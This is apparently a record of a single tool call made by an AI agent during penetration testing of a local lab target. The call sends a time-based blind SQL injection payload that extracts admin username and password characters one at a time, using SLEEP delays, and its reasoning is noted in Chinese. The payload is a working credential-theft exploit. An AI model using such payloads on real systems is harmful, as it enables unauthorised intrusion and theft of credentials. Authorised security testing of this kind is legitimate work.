# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试第2字符ASCII=102(f)以完成第2字符提取

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 若延迟\u003e3s则第2字符为f(102), 否则需重新评估","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"category=Nature' AND IF(ASCII(SUBSTRING((SELECT CONCAT(username,0x3a,password) FROM admins LIMIT 1),2,1))=102,SLEEP(3),0)-- -","redirect-times":0,"show-request":"yes","timeout":20,"url":"http://127.0.0.1:32843/index.php"},"human_readable_thought":"测试第2字符ASCII=102(f)以完成第2字符提取","identifier":"sqli_time_blind_char2_f","next_movements":[]}
```

